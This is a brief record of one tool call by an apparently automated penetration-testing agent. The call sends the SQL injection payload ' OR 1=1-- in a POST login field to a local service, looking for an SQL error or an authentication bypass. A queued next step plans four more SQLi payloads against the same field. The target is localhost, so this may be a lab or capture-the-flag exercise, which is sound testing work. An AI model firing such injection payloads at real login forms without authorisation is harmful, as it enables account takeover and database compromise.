# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check for SQL error or auth bypass vs normal 302","directly_call_identifier":"sqli_payload1_or_1eq1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=' OR 1=1--","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32773/"},"next_movements":[{"content":"对username字段发送4条SQLi payload并记录响应差异","id":"sqli_test_4payloads","op":"add"}],"server_name":""}
```

